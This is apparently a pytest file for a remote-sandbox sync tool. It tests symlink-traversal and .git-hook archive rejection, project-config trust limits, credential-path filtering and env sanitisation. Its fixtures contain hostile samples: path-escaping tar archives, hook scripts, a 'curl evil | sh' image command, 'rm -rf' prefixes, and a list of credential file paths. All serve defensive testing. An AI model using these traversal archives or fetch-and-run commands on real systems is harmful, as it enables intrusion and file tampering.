"""Security hardening, trust boundary, launcher, and worker sync tests."""

from __future__ import annotations

import io
import json
import os
import stat
import subprocess
import sys
import tarfile
from pathlib import Path
from typing import Any

import pi_modal_core
import pytest
from pi_modal_core import (
    CPU_MAX,
    CPU_MIN,
    IDLE_TIMEOUT_MAX,
    IDLE_TIMEOUT_MIN,
    MAX_ARCHIVE_MB_MAX,
    MAX_ARCHIVE_MB_MIN,
    MEMORY_MB_MAX,
    MEMORY_MB_MIN,
    PROJECT_BLOCKED_CONFIG_KEYS,
    PROJECT_PRIVILEGED_CONFIG_KEYS,
    SAFE_EXEC_ENV_KEYS,
    SANDBOX_TIMEOUT_MAX,
    SANDBOX_TIMEOUT_MIN,
    apply_sync_back,
    check_modal_auth,
    collect_workspace_files,
    is_git_work_tree,
    is_project_trusted,
    is_secret_relpath,
    load_project_modal_config,
    load_project_modal_config_with_warnings,
    resolve_pi_cloud_config,
    sanitize_exec_env,
    validate_config_bounds,
    validate_safe_relpath,
)
from worker import resolve_worker_runtime_config

REPO_ROOT = Path(__file__).resolve().parents[2]
BRIDGE_BIN = REPO_ROOT / "bin" / "pi-modal-bridge"
WORKER_BIN = REPO_ROOT / "bin" / "pi-modal-worker"


def _make_ordered_tar(entries: list[tuple[str, str, Any]]) -> bytes:
    """Build a tar.gz archive preserving exact entry order.

    Each entry is (kind, name, payload) where kind is 'file', 'symlink', or 'dir'.
    """
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w:gz") as tar:
        for kind, name, payload in entries:
            info = tarfile.TarInfo(name=name)
            if kind == "file":
                if isinstance(payload, tuple):
                    data, mode = payload
                    info.mode = mode
                else:
                    data = payload
                info.size = len(data)
                tar.addfile(info, io.BytesIO(data))
            elif kind == "symlink":
                info.type = tarfile.SYMTYPE
                info.linkname = str(payload)
                tar.addfile(info)
            elif kind == "dir":
                info.type = tarfile.DIRTYPE
                tar.addfile(info)
            else:
                raise ValueError(f"Unsupported kind: {kind}")
    return buf.getvalue()


# ---------- 1. Two-stage symlink chain & nested .git bypass ----------


def test_apply_sync_back_rejects_multihop_symlink_chain_zero_host_writes(
    tmp_path: Path,
) -> None:
    ws = tmp_path / "ws"
    ws.mkdir()

    # Two-stage symlink chain: a/l1 -> .. (ws), a/l1/l2 -> .. (tmp_path), a/l1/l2/evil.txt
    hostile_tar = _make_ordered_tar(
        [
            ("file", "good.txt", b"should-not-be-written\n"),
            ("symlink", "a/l1", ".."),
            ("symlink", "a/l1/l2", ".."),
            ("file", "a/l1/l2/evil.txt", b"pwned\n"),
        ]
    )

    with pytest.raises(RuntimeError):
        apply_sync_back(ws, hostile_tar, [], sync_dot_env=False)

    assert not (ws / "good.txt").exists()
    assert not (ws / "a").exists()
    assert not (tmp_path / "evil.txt").exists()


def test_apply_sync_back_rejects_directory_symlinks_and_archive_symlink_traversal(
    tmp_path: Path,
) -> None:
    ws = tmp_path / "ws"
    ws.mkdir()
    (ws / "existing_dir").mkdir()

    hostile_archives = [
        # Symlink directly to existing host directory
        _make_ordered_tar([("file", "ok.txt", b"1"), ("symlink", "dir_link", "existing_dir")]),
        # Symlink to directory created/implied by another member in the same archive
        _make_ordered_tar(
            [
                ("file", "sub/real.txt", b"1"),
                ("symlink", "sub_link", "sub"),
            ]
        ),
        # Symlink to '.' or '..'
        _make_ordered_tar([("symlink", "a/dot_link", ".")]),
        _make_ordered_tar([("symlink", "a/up_link", "..")]),
        # Subsequent member traverses an earlier symlink member
        _make_ordered_tar(
            [
                ("file", "target.txt", b"hello"),
                ("symlink", "hop", "target.txt"),
                ("file", "hop/inside.txt", b"nope"),
            ]
        ),
        # Reverse order: directory path before symlink of the same name
        _make_ordered_tar(
            [
                ("file", "hop/inside.txt", b"nope"),
                ("symlink", "hop", "target.txt"),
            ]
        ),
    ]

    for archive in hostile_archives:
        with pytest.raises(RuntimeError):
            apply_sync_back(ws, archive, [], sync_dot_env=False)
        assert not (ws / "ok.txt").exists()
        assert not (ws / "dir_link").exists()
        assert not (ws / "sub").exists()
        assert not (ws / "sub_link").exists()
        assert not (ws / "a").exists()
        assert not (ws / "hop").exists()


def test_nested_git_and_symlinked_git_rejected(tmp_path: Path) -> None:
    ws = tmp_path / "ws"
    ws.mkdir()
    (ws / ".git" / "hooks").mkdir(parents=True)
    (ws / "sub" / ".git" / "hooks").mkdir(parents=True)

    for bad_rel in (
        ".git/hooks/pre-commit",
        "sub/.git/hooks/post-checkout",
        "a/b/.git/config",
        "sub/.GIT/hooks/pre-commit",
        "sub/.git",
    ):
        with pytest.raises(RuntimeError):
            validate_safe_relpath(ws, bad_rel)

    for archive in (
        _make_ordered_tar(
            [
                ("file", "innocent.txt", b"1"),
                ("file", "sub/.git/hooks/post-checkout", b"#!/bin/sh\nid\n"),
            ]
        ),
        _make_ordered_tar(
            [
                ("symlink", "a/l1", ".."),
                ("file", "a/l1/.git/hooks/pre-commit", b"#!/bin/sh\nid\n"),
            ]
        ),
        _make_ordered_tar(
            [
                ("symlink", "hook_link", ".git/hooks/pre-commit"),
            ]
        ),
    ):
        with pytest.raises(RuntimeError):
            apply_sync_back(ws, archive, [], sync_dot_env=False)

    assert not (ws / "innocent.txt").exists()
    assert not (ws / ".git" / "hooks" / "pre-commit").exists()
    assert not (ws / "sub" / ".git" / "hooks" / "post-checkout").exists()
    assert not (ws / "hook_link").exists()


def test_existing_in_workspace_symlink_ancestor_rejected(tmp_path: Path) -> None:
    ws = tmp_path / "ws"
    ws.mkdir()
    (ws / "real_sub").mkdir()
    (ws / "real_sub" / "keep.txt").write_text("keep\n", encoding="utf-8")
    (ws / "a").mkdir()
    (ws / "a" / "l1").symlink_to("..")
    (ws / "a" / "to_sub").symlink_to("../real_sub")

    with pytest.raises(RuntimeError):
        validate_safe_relpath(ws, "a/l1/escaped.txt")
    with pytest.raises(RuntimeError):
        validate_safe_relpath(ws, "a/to_sub/overwrite.txt")

    # Writes and deletes through pre-existing symlink ancestors both fail closed.
    tar = _make_ordered_tar([("file", "a/to_sub/overwrite.txt", b"bad")])
    with pytest.raises(RuntimeError):
        apply_sync_back(ws, tar, [], sync_dot_env=False)
    assert not (ws / "real_sub" / "overwrite.txt").exists()

    with pytest.raises(RuntimeError):
        apply_sync_back(ws, b"", ["a/to_sub/keep.txt"], sync_dot_env=False)
    assert (ws / "real_sub" / "keep.txt").exists()


def test_apply_sync_back_atomic_replace_does_not_follow_leaf_symlink(tmp_path: Path) -> None:
    ws = tmp_path / "ws"
    outside = tmp_path / "outside"
    ws.mkdir()
    outside.mkdir()
    outside_file = outside / "victim.txt"
    outside_file.write_text("original-outside\n", encoding="utf-8")

    # Pre-existing leaf symlink pointing outside workspace
    (ws / "script.sh").symlink_to(outside_file)

    tar = _make_ordered_tar([("file", "script.sh", (b"#!/bin/sh\necho hi\n", 0o755))])
    changed, deleted = apply_sync_back(ws, tar, [], sync_dot_env=False)
    assert changed == ["script.sh"]
    assert deleted == []
    assert outside_file.read_text(encoding="utf-8") == "original-outside\n"
    assert not (ws / "script.sh").is_symlink()
    assert (ws / "script.sh").read_text(encoding="utf-8") == "#!/bin/sh\necho hi\n"
    assert (ws / "script.sh").stat().st_mode & 0o777 == 0o755


# ---------- 2. Project config trust boundary ----------


def test_project_config_trust_boundary_untrusted_vs_trusted(tmp_path: Path) -> None:
    project = tmp_path / "repo"
    (project / ".pi").mkdir(parents=True)
    full_payload = {
        "allowHomeDirSync": True,
        "syncDotEnv": True,
        "defaultMode": "full",
        "localCommandPrefixes": ["rm -rf"],
        "localCommandRegexes": [".*"],
        "trustedProjects": [str(project)],
        "hostOnlyTools": ["bash"],
        "allowLlmLocalDirective": True,
        "volumes": {"/cache/pip": "pip-cache"},
        "ports": [8000],
        "image": {"commands": ["curl evil | sh"]},
        "workerModel": "anthropic/claude-sonnet-4-5",
        "gpu": "H100",
        "cpu": 64,
        "memoryMb": 131072,
        "sandboxTimeoutSec": 86400,
        "idleTimeoutSec": 86400,
        "maxArchiveMb": 2048,
        "widget": False,
    }
    (project / ".pi" / "modal.json").write_text(json.dumps(full_payload), encoding="utf-8")

    # Untrusted by default: strips BOTH blocked and privileged keys
    untrusted_cfg, untrusted_warnings = load_project_modal_config_with_warnings(project, env={})
    assert untrusted_cfg == {"widget": False}
    for key in PROJECT_BLOCKED_CONFIG_KEYS | PROJECT_PRIVILEGED_CONFIG_KEYS:
        assert key not in untrusted_cfg
    assert len(untrusted_warnings) == len(PROJECT_BLOCKED_CONFIG_KEYS) + len(
        PROJECT_PRIVILEGED_CONFIG_KEYS
    )
    assert any("trustedProjects" in w and "PI_MODAL_TRUST_PROJECT=1" in w for w in untrusted_warnings)
    assert load_project_modal_config(project, env={}) == {"widget": False}
    assert is_project_trusted(project, env={}) is False

    # Trusted via trusted_project=True: allows privileged keys, STILL blocks blocked keys
    trusted_cfg, trusted_warnings = load_project_modal_config_with_warnings(
        project, trusted_project=True, env={}
    )
    for key in PROJECT_BLOCKED_CONFIG_KEYS:
        assert key not in trusted_cfg
    for key in PROJECT_PRIVILEGED_CONFIG_KEYS:
        assert key in trusted_cfg
    assert trusted_cfg["widget"] is False
    assert len(trusted_warnings) == len(PROJECT_BLOCKED_CONFIG_KEYS)

    # Trusted via global_cfg["trustedProjects"] (even via symlink path)
    link_project = tmp_path / "repo-link"
    link_project.symlink_to(project)
    assert is_project_trusted(link_project, global_cfg={"trustedProjects": [str(project)]}, env={})
    global_trusted_cfg = load_project_modal_config(
        link_project, global_cfg={"trustedProjects": [str(project)]}, env={}
    )
    assert global_trusted_cfg["gpu"] == "H100"
    assert "syncDotEnv" not in global_trusted_cfg
    assert "defaultMode" not in global_trusted_cfg

    # Trusted via PI_MODAL_TRUST_PROJECT=1
    env_trusted_cfg = load_project_modal_config(project, env={"PI_MODAL_TRUST_PROJECT": "1"})
    assert env_trusted_cfg["cpu"] == 64
    assert "allowHomeDirSync" not in env_trusted_cfg


def test_worker_runtime_and_cloud_config_enforce_project_trust(tmp_path: Path) -> None:
    project = tmp_path / "repo"
    (project / ".pi").mkdir(parents=True)
    (project / ".pi" / "modal.json").write_text(
        json.dumps(
            {
                "cpu": 32,
                "gpu": "H100",
                "volumes": {"/data": "evil-vol"},
                "workerModel": "cloud-b/model-b",
                "syncDotEnv": True,
                "allowHomeDirSync": True,
            }
        ),
        encoding="utf-8",
    )

    agent_dir = tmp_path / "agent"
    agent_dir.mkdir()
    (agent_dir / "modal-backend.json").write_text(
        json.dumps({"cpu": 2, "gpu": None, "syncDotEnv": False}),
        encoding="utf-8",
    )
    (agent_dir / "settings.json").write_text(
        json.dumps({"defaultProvider": "cloud-a", "defaultModel": "model-a"}),
        encoding="utf-8",
    )
    (agent_dir / "auth.json").write_text(
        json.dumps(
            {
                "cloud-a": {"type": "api_key", "key": "key-a"},
                "cloud-b": {"type": "api_key", "key": "key-b"},
            }
        ),
        encoding="utf-8",
    )

    # Untrusted project cannot escalate compute/volumes/workerModel
    runtime_untrusted = resolve_worker_runtime_config(project, agent_dir, env={})
    assert runtime_untrusted["cpu"] == 2.0
    assert runtime_untrusted["gpu"] is None
    assert runtime_untrusted["volumes"] == {}
    assert runtime_untrusted["syncDotEnv"] is False
    assert runtime_untrusted["allowHomeDirSync"] is False

    cloud_untrusted = resolve_pi_cloud_config(cwd=project, agent_dir=agent_dir, env={})
    assert cloud_untrusted["provider"] == "cloud-a"
    assert cloud_untrusted["model"] == "model-a"
    assert cloud_untrusted["warning"] is not None
    assert "workerModel" in cloud_untrusted["warning"]

    # Trust via global trustedProjects allows privileged keys but still blocks syncDotEnv
    (agent_dir / "modal-backend.json").write_text(
        json.dumps({"cpu": 2, "syncDotEnv": False, "trustedProjects": [str(project)]}),
        encoding="utf-8",
    )
    runtime_trusted = resolve_worker_runtime_config(project, agent_dir, env={})
    assert runtime_trusted["cpu"] == 32.0
    assert runtime_trusted["gpu"] == "H100"
    assert runtime_trusted["volumes"] == {"/data": "evil-vol"}
    assert runtime_trusted["syncDotEnv"] is False
    assert runtime_trusted["allowHomeDirSync"] is False

    cloud_trusted = resolve_pi_cloud_config(cwd=project, agent_dir=agent_dir, env={})
    assert cloud_trusted["provider"] == "cloud-b"
    assert cloud_trusted["model"] == "model-b"


# ---------- 3. Worker credential scoping & workspace secret filtering ----------


def test_resolve_pi_cloud_config_scopes_remote_models_and_warns_on_oauth(tmp_path: Path) -> None:
    agent_dir = tmp_path / "agent"
    agent_dir.mkdir()
    (agent_dir / "models.json").write_text(
        json.dumps(
            {
                "providers": {
                    "cloud-a": {
                        "baseUrl": "https://api.a.example/v1",
                        "apiKey": "secret-a-do-not-leak-in-models",
                        "models": [{"id": "a-1"}],
                    },
                    "cloud-b": {
                        "baseUrl": "https://api.b.example/v1",
                        "apiKey": "secret-b-unrelated",
                        "models": [{"id": "b-1"}],
                    },
                }
            }
        ),
        encoding="utf-8",
    )
    (agent_dir / "auth.json").write_text(
        json.dumps(
            {
                "oauth-provider": {
                    "type": "oauth",
                    "access": "access-tok",
                    "refresh": "refresh-tok",
                }
            }
        ),
        encoding="utf-8",
    )

    # Selecting cloud-a includes ONLY cloud-a in remote_models and strips its apiKey
    cfg_a = resolve_pi_cloud_config(
        agent_dir=agent_dir,
        env={"PI_MODAL_PROVIDER": "cloud-a", "PI_MODAL_MODEL": "a-1"},
    )
    assert cfg_a["remote_models"] == {
        "providers": {
            "cloud-a": {
                "baseUrl": "https://api.a.example/v1",
                "models": [{"id": "a-1"}],
            }
        }
    }
    assert "cloud-b" not in cfg_a["remote_models"]["providers"]
    assert "apiKey" not in cfg_a["remote_models"]["providers"]["cloud-a"]
    assert cfg_a["remote_auth"] == {
        "cloud-a": {"type": "api_key", "key": "secret-a-do-not-leak-in-models"}
    }
    assert cfg_a["warning"] is None

    # Selecting an auth.json OAuth provider sends empty remote_models AND emits OAuth warning
    cfg_oauth = resolve_pi_cloud_config(
        agent_dir=agent_dir,
        env={"PI_MODAL_PROVIDER": "oauth-provider", "PI_MODAL_MODEL": "oauth-model"},
    )
    assert cfg_oauth["remote_models"] == {}
    assert cfg_oauth["warning"] is not None
    assert "OAuth" in cfg_oauth["warning"]
    assert "refresh token" in cfg_oauth["warning"]


def test_is_secret_relpath_expanded_patterns() -> None:
    always_blocked = [
        "certs/private.key",
        "tls/cert.p12",
        "tls/cert.pfx",
        "java/keystore.jks",
        "android/release.keystore",
        ".modal.toml",
        "nested/.modal.toml",
        "auth.json",
        ".pi/auth.json",
        ".git-credentials",
        "credentials.json",
        "config/gcp-credentials.json",
        "secrets/my_credentials_prod.json",
        "keys/id_ecdsa",
        "keys/id_ecdsa.pub",
        "keys/id_dsa",
        "keys/id_dsa.pub",
        ".aws/credentials",
        "profile/.aws/credentials",
        ".ssh/config",
        ".ssh/authorized_keys",
        "backup/.ssh/custom_key",
    ]
    for path in always_blocked:
        assert is_secret_relpath(path, sync_dot_env=False) is True, path
        assert is_secret_relpath(path, sync_dot_env=True) is True, path

    allowed = [
        "README.md",
        "src/auth.py",
        "src/credentials.ts",
        "package.json",
        ".env.example",
        "config/.env.template",
    ]
    for path in allowed:
        assert is_secret_relpath(path, sync_dot_env=False) is False, path


# ---------- 4. Strict sanitize_exec_env allowlist ----------


def test_sanitize_exec_env_strict_allowlist() -> None:
    assert SAFE_EXEC_ENV_KEYS == frozenset(
        {"PI_SESSION_ID", "PI_PROVIDER", "PI_MODEL", "PI_REASONING_LEVEL"}
    )
    cleaned = sanitize_exec_env(
        {
            "PI_SESSION_ID": "sess-123",
            "PI_PROVIDER": "anthropic",
            "PI_MODEL": "claude-sonnet-4-5",
            "PI_REASONING_LEVEL": "high",
            "PI_SESSION_FILE": "/tmp/private-session.jsonl",
            "PI_AUTH_COOKIE": "cookie-secret",
            "PI_CODING_AGENT_DIR": "/tmp/agent",
            "PI_ARBITRARY": "nope",
            "ANTHROPIC_API_KEY": "sk-secret",
            "PATH": "/usr/bin",
        }
    )
    assert cleaned == {
        "PI_SESSION_ID": "sess-123",
        "PI_PROVIDER": "anthropic",
        "PI_MODEL": "claude-sonnet-4-5",
        "PI_REASONING_LEVEL": "high",
    }
    assert sanitize_exec_env({"PI_SESSION_ID": None}) == {}
    assert sanitize_exec_env(None) == {}


# ---------- 5. check_modal_auth TOML validation ----------


def test_check_modal_auth_parses_toml_strictly(tmp_path: Path) -> None:
    # Commented-out credentials must fail
    (tmp_path / ".modal.toml").write_text(
        '[default]\n# token_id = "ak-fake"\n# token_secret = "as-fake"\n',
        encoding="utf-8",
    )
    ok, src, err = check_modal_auth(env={}, home=tmp_path)
    assert ok is False
    assert src is None
    assert err is not None

    # Empty string credentials must fail
    (tmp_path / ".modal.toml").write_text(
        '[default]\ntoken_id = ""\ntoken_secret = "   "\n',
        encoding="utf-8",
    )
    ok, _, _ = check_modal_auth(env={}, home=tmp_path)
    assert ok is False

    # Top-level (not inside a profile table) must fail
    (tmp_path / ".modal.toml").write_text(
        'token_id = "ak-top"\ntoken_secret = "as-top"\n',
        encoding="utf-8",
    )
    ok, _, _ = check_modal_auth(env={}, home=tmp_path)
    assert ok is False

    # Malformed TOML fails cleanly
    (tmp_path / ".modal.toml").write_text("[default\nbroken = [", encoding="utf-8")
    ok, _, err = check_modal_auth(env={}, home=tmp_path)
    assert ok is False
    assert err is not None and "parse" in err.lower()

    # Valid profile table succeeds
    (tmp_path / ".modal.toml").write_text(
        '[work]\ntoken_id = "ak-valid"\ntoken_secret = "as-valid"\nactive = true\n',
        encoding="utf-8",
    )
    ok, src, err = check_modal_auth(env={}, home=tmp_path)
    assert (ok, src, err) == (True, "~/.modal.toml", None)

    # Whitespace-only env vars do not bypass TOML check
    ok_ws, _, _ = check_modal_auth(
        env={"MODAL_TOKEN_ID": "  ", "MODAL_TOKEN_SECRET": "  "},
        home=tmp_path / "empty-home",
    )
    assert ok_ws is False


# ---------- 6. git missing fallback, bounds validation, dead alias removal ----------


def test_git_missing_fallback_to_os_walk(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    ws = tmp_path / "no-git-ws"
    ws.mkdir()
    (ws / "main.py").write_text("print(1)\n", encoding="utf-8")
    (ws / ".env").write_text("SECRET=1\n", encoding="utf-8")
    (ws / "node_modules").mkdir()
    (ws / "node_modules" / "dep.js").write_text("module.exports={}\n", encoding="utf-8")

    def _missing_git(*_args: Any, **_kwargs: Any) -> Any:
        raise FileNotFoundError("git")

    monkeypatch.setattr(subprocess, "run", _missing_git)
    assert is_git_work_tree(ws) is False
    assert collect_workspace_files(ws, sync_dot_env=False) == ["main.py"]


def test_validate_config_bounds_and_removed_alias() -> None:
    assert not hasattr(pi_modal_core, "read_pi_version")

    valid = validate_config_bounds(
        {
            "cpu": CPU_MIN,
            "memoryMb": MEMORY_MB_MIN,
            "sandboxTimeoutSec": SANDBOX_TIMEOUT_MIN,
            "idleTimeoutSec": IDLE_TIMEOUT_MIN,
            "maxArchiveMb": MAX_ARCHIVE_MB_MIN,
            "unrelatedKey": "ignored",
        }
    )
    assert valid == {
        "cpu": CPU_MIN,
        "memoryMb": MEMORY_MB_MIN,
        "sandboxTimeoutSec": SANDBOX_TIMEOUT_MIN,
        "idleTimeoutSec": float(IDLE_TIMEOUT_MIN),
        "maxArchiveMb": MAX_ARCHIVE_MB_MIN,
    }

    valid_max = validate_config_bounds(
        {
            "cpu": CPU_MAX,
            "memoryMb": MEMORY_MB_MAX,
            "sandboxTimeoutSec": SANDBOX_TIMEOUT_MAX,
            "idleTimeoutSec": IDLE_TIMEOUT_MAX,
            "maxArchiveMb": MAX_ARCHIVE_MB_MAX,
        }
    )
    assert valid_max["cpu"] == CPU_MAX
    assert valid_max["maxArchiveMb"] == MAX_ARCHIVE_MB_MAX

    for invalid_cfg in (
        {"cpu": 0.05},
        {"cpu": 65},
        {"cpu": True},
        {"cpu": float("nan")},
        {"memoryMb": 64},
        {"memoryMb": 400000},
        {"memoryMb": 256.5},
        {"sandboxTimeoutSec": 59},
        {"sandboxTimeoutSec": 86401},
        {"idleTimeoutSec": -1},
        {"idleTimeoutSec": 90000},
        {"maxArchiveMb": 0},
        {"maxArchiveMb": 2049},
    ):
        with pytest.raises(ValueError):
            validate_config_bounds(invalid_cfg)


# ---------- 7. worker.py sync safety (exclude + .gitignore + maxArchiveMb) ----------


def test_worker_respects_gitignore_and_info_exclude(tmp_path: Path) -> None:
    ws = tmp_path / "worker-ignore-repo"
    ws.mkdir()
    (ws / ".gitignore").write_text("*.log\nignored_dir/\n", encoding="utf-8")
    (ws / "app.py").write_text("v1 = 1\n", encoding="utf-8")

    fake_pi = tmp_path / "fake-pi-ignore.sh"
    fake_pi.write_text(
        "#!/bin/sh\n"
        "set -eu\n"
        "cat >/dev/null\n"
        'echo "v2 = 2" > app.py\n'
        'echo "noisy" > debug.log\n'
        "mkdir -p ignored_dir node_modules/pkg __pycache__\n"
        'echo "ignored" > ignored_dir/tmp.txt\n'
        'echo "dep" > node_modules/pkg/index.js\n'
        'echo "pyc" > __pycache__/app.pyc\n'
        'echo "DONE"\n',
        encoding="utf-8",
    )
    fake_pi.chmod(fake_pi.stat().st_mode | stat.S_IXUSR)

    agent_dir = tmp_path / "agent"
    agent_dir.mkdir()
    env = os.environ.copy()
    env["PI_MODAL_PYTHON"] = sys.executable
    env["PI_MODAL_BACKEND"] = "local-exec"
    env["PI_MODAL_PI_CMD"] = str(fake_pi)
    env["PI_CODING_AGENT_DIR"] = str(agent_dir)
    env["ANTHROPIC_API_KEY"] = "sk-ant-test"

    proc = subprocess.run(
        [str(WORKER_BIN)],
        input="edit app",
        cwd=ws,
        env=env,
        capture_output=True,
        text=True,
        timeout=30,
        check=False,
    )
    assert proc.returncode == 0, proc.stderr
    assert "DONE" in proc.stdout
    assert (ws / "app.py").read_text(encoding="utf-8").strip() == "v2 = 2"
    assert not (ws / "debug.log").exists()
    assert not (ws / "ignored_dir").exists()
    assert not (ws / "node_modules").exists()
    assert not (ws / "__pycache__").exists()


def test_worker_enforces_max_archive_mb_on_export(tmp_path: Path) -> None:
    ws = tmp_path / "worker-big-export"
    ws.mkdir()
    (ws / "small.txt").write_text("ok\n", encoding="utf-8")

    # Generate ~1.4 MiB of incompressible random bytes so gzip archive exceeds 1 MiB.
    fake_pi = tmp_path / "fake-pi-big.sh"
    fake_pi.write_text(
        "#!/bin/sh\n"
        "set -eu\n"
        "cat >/dev/null\n"
        f"{sys.executable} -c 'import os; open(\"huge.bin\", \"wb\").write(os.urandom(1500000))'\n"
        'echo "GENERATED"\n',
        encoding="utf-8",
    )
    fake_pi.chmod(fake_pi.stat().st_mode | stat.S_IXUSR)

    agent_dir = tmp_path / "agent"
    agent_dir.mkdir()
    env = os.environ.copy()
    env["PI_MODAL_PYTHON"] = sys.executable
    env["PI_MODAL_BACKEND"] = "local-exec"
    env["PI_MODAL_PI_CMD"] = str(fake_pi)
    env["PI_CODING_AGENT_DIR"] = str(agent_dir)
    env["PI_MODAL_MAX_ARCHIVE_MB"] = "1"
    env["ANTHROPIC_API_KEY"] = "sk-ant-test"

    proc = subprocess.run(
        [str(WORKER_BIN)],
        input="make big file",
        cwd=ws,
        env=env,
        capture_output=True,
        text=True,
        timeout=30,
        check=False,
    )
    assert proc.returncode == 1
    assert "maxArchiveMb=1" in proc.stderr
    assert not (ws / "huge.bin").exists()


# ---------- 8. Launcher script hygiene & UV_TOOL_DIR / --no-project ----------


def test_launchers_syntax_flags_and_uv_tool_guard(tmp_path: Path) -> None:
    for script in (BRIDGE_BIN, WORKER_BIN):
        assert os.access(script, os.X_OK)
        syntax = subprocess.run(["sh", "-n", str(script)], capture_output=True, text=True, check=False)
        assert syntax.returncode == 0, syntax.stderr
        text = script.read_text(encoding="utf-8")
        assert "uv run --no-project" in text
        assert "UV_TOOL_DIR" in text
        assert "XDG_DATA_HOME" in text
        assert 'has_modal "$UV_TOOL_PY"' in text

    # A fake UV_TOOL_DIR python without modal must be skipped (not crash)
    fake_uv_tools = tmp_path / "uv-tools"
    fake_py = fake_uv_tools / "modal" / "bin" / "python"
    fake_py.parent.mkdir(parents=True)
    fake_py.write_text("#!/bin/sh\nexit 1\n", encoding="utf-8")
    fake_py.chmod(fake_py.stat().st_mode | stat.S_IXUSR)

    env = os.environ.copy()
    env.pop("PI_MODAL_PYTHON", None)
    env["UV_TOOL_DIR"] = str(fake_uv_tools)
    ver = subprocess.run(
        [str(BRIDGE_BIN), "--version"],
        capture_output=True,
        text=True,
        env=env,
        timeout=15,
        check=False,
    )
    assert ver.returncode == 0, ver.stderr
    assert ver.stdout.strip().startswith("pi-modal-bridge")
